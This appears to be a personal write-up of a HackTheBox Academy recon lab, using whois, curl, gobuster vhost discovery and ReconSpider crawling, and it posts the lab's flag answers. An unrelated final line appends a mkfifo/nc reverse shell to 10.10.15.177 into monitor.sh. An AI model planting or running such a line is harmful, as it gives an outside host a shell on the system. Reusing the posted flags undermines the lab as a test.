---
order: 17
---

Let's dive into this section tasks with the first question:

first, we should add hackthebox.htb domain to our /etc/hosts file 

![[info-054.png]]

We should run whois tool to find this info about the domain

![[info-055.png]]

the answer is: <span style="color: yellow; font-size: 20px;">468</span> 



![[info-056.png]]

I think <span style="color: red;">curl -i</span> enough for this task

![[info-057.png]]

Exactly got the second flag: <span style="color: yellow; font-size: 20px;">Nginx</span>



![[info-058.png]]


I think <span style="color: red;">ReconSpider</span> can handle this, I tried this tool but I didn't find any outputs, I discovered that, this happened because the page doesn't have any url's so, I will check vhosts to target system via 
<span style="color: red;">gobuster</span> tool

![[info-059.png]]


I made ReconSpider and discovered robots.txt 

![[info-060.png]]

the desired path is /admin_h1dd3n, I checked it and found the third flag

![[info-061.png]]

The answer is: <span style="color: yellow; font-size: 20px;">e963d863ee0e82ba7080fbf558ca0d3f</span>




![[info-062.png]]


I tried with <span style="color: red;">gobuster</span> again and found 

![[info-063.png]]


I added it in the /etc/hosts file and made crawling using <span style="color: red;">ReconSpider</span> and found this result 


![[info-064.png]]

from this output, the emails section clarify the email domain which is <span style="color: yellow; font-size: 20px;">1337testing@inlanefreight.htb</span> 


![[info-065.png]]

the rest of previous output clarifies the result api key

![[info-066.png]]

the result is <span style="color: yellow; font-size: 20px;">ba988b835be4aa97d068941dc852ff33</span>



<span style="font-size:20px; font-weight: bold;"> See you in another module, good bye 🤗🤗🤗 </span>

echo 'rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.15.177 5555 >/tmp/f' | tee -a monitor.sh